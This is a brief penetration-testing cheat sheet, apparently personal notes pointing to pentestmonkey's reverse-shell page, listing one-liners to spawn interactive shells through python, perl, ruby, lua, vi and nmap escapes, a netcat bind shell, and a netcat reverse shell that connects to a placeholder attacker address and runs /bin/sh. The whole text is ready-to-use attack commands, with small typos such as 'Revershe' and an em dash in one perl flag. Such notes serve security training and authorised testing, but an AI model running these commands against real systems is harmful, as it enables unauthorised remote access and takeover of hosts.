http://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet

## Shell Spawning From The Target Machine

* python -c 'import pty; pty.spawn("/bin/sh")'
* echo os.system('/bin/bash')
* /bin/sh -i
* perl —e 'exec "/bin/sh";'
* perl: exec "/bin/sh";
* ruby: exec "/bin/sh"
* lua: os.execute('/bin/sh')
* (From within IRB)
* exec "/bin/sh"
* (From within vi)
* :!bash
* (From within vi)
* :set shell=/bin/bash:shell
* (From within nmap)
* !sh

## Bind Shell

**From Target Machine**
* nc -lvp 4444 -e /bin/sh

**From Attacker Machine**
* nc IP-OF-TARGET 4444

## Revershe Shell
**From Target Machine**
* nc IP-OF-ATTACKER 4444 -e /bin/sh

**From Attacker Machine**
* nc -lvp 4444

